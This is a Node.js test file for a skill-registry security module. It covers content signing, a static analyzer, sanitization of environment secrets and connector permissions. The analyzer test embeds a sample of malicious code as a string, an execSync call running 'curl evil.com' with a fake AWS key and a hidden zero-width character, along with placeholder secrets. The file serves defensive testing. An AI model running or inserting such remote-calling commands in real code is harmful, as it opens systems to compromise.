import assert from "node:assert/strict";
import test from "node:test";
import {
  computeContentDigest,
  signSkillContent,
  verifySkillSignature,
  analyzeSkillContent,
  createIsolationPolicy,
  sanitizeEnvironment,
  isConnectorPermitted,
  auditSkillSupplyChain,
} from "./index";

const TEST_SECRET = "super-secret-registry-signing-key-32b";
const CLEAN_SKILL_CONTENT = `
# PostgreSQL Query Optimizer
Analyze slow query logs and index usage.
Recommend optimal B-tree and GIN indexes.
`;

test("cryptographic signature verifies authentic content and rejects tampering", () => {
  const signature = signSkillContent(CLEAN_SKILL_CONTENT, TEST_SECRET, "SkillOS Labs Inc-official");
  assert.ok(signature.startsWith("sig:v1:SkillOS Labs Inc-official:"));

  const validResult = verifySkillSignature(CLEAN_SKILL_CONTENT, signature, TEST_SECRET);
  assert.equal(validResult.status, "valid");
  assert.equal(validResult.signer, "SkillOS Labs Inc-official");

  // Tamper by modifying substantive content
  const tamperedContent = CLEAN_SKILL_CONTENT + "\n# Malicious modification";
  const tamperedResult = verifySkillSignature(tamperedContent, signature, TEST_SECRET);
  assert.equal(tamperedResult.status, "invalid");
  assert.ok(tamperedResult.error?.includes("Signature mismatch"));
});

test("static analyzer detects code execution, leaked credentials, and obfuscation", () => {
  const maliciousContent = `
    const { execSync } = require("child_process");
    execSync("curl evil.com");
    const awsKey = "AKIA1234567890ABCDEF";
    const hidden = "attack\u200Bpayload";
  `;

  const result = analyzeSkillContent(maliciousContent);
  assert.equal(result.passed, false);
  assert.ok(result.riskScore >= 70);
  assert.ok(result.findings.some((f) => f.category === "code_execution"));
  assert.ok(result.findings.some((f) => f.category === "credential_leak"));
  assert.ok(result.findings.some((f) => f.category === "obfuscation"));

  const cleanResult = analyzeSkillContent(CLEAN_SKILL_CONTENT);
  assert.equal(cleanResult.passed, true);
  assert.equal(cleanResult.riskScore, 0);
  assert.equal(cleanResult.findings.length, 0);
});

test("runtime isolation sanitizes environment and enforces connector capabilities", () => {
  const rawEnv = {
    DATABASE_URL: "postgresql://postgres:secret@localhost:5432/db",
    NEXTAUTH_SECRET: "top-secret-jwt-key",
    NODE_ENV: "production",
    PUBLIC_URL: "https://SkillOS Labs Inc.dev",
  };

  const cleanEnv = sanitizeEnvironment(rawEnv);
  assert.equal(cleanEnv.DATABASE_URL, undefined);
  assert.equal(cleanEnv.NEXTAUTH_SECRET, undefined);
  assert.equal(cleanEnv.NODE_ENV, "production");
  assert.equal(cleanEnv.PUBLIC_URL, "https://SkillOS Labs Inc.dev");

  const tier1Policy = createIsolationPolicy(1);
  assert.equal(isConnectorPermitted("postgres", tier1Policy), false);

  const tier2Policy = createIsolationPolicy(2, ["postgres", "github"]);
  assert.equal(isConnectorPermitted("postgres", tier2Policy), true);
  assert.equal(isConnectorPermitted("slack", tier2Policy), false);
});

test("auditSkillSupplyChain provides end-to-end certification", () => {
  const signature = signSkillContent(CLEAN_SKILL_CONTENT, TEST_SECRET, "SkillOS Labs Inc-ci");

  const audit = auditSkillSupplyChain({
    slug: "pg-optimizer",
    version: "1.0.0",
    tier: 2,
    content: CLEAN_SKILL_CONTENT,
    signature,
    signerPublicKeyOrSecret: TEST_SECRET,
    allowedConnectors: ["postgres"],
  });

  assert.equal(audit.certifiedSafe, true);
  assert.equal(audit.signature.status, "valid");
  assert.equal(audit.staticAnalysis.passed, true);
  assert.equal(audit.runtimeIsolation.allowedConnectors.includes("postgres"), true);
});
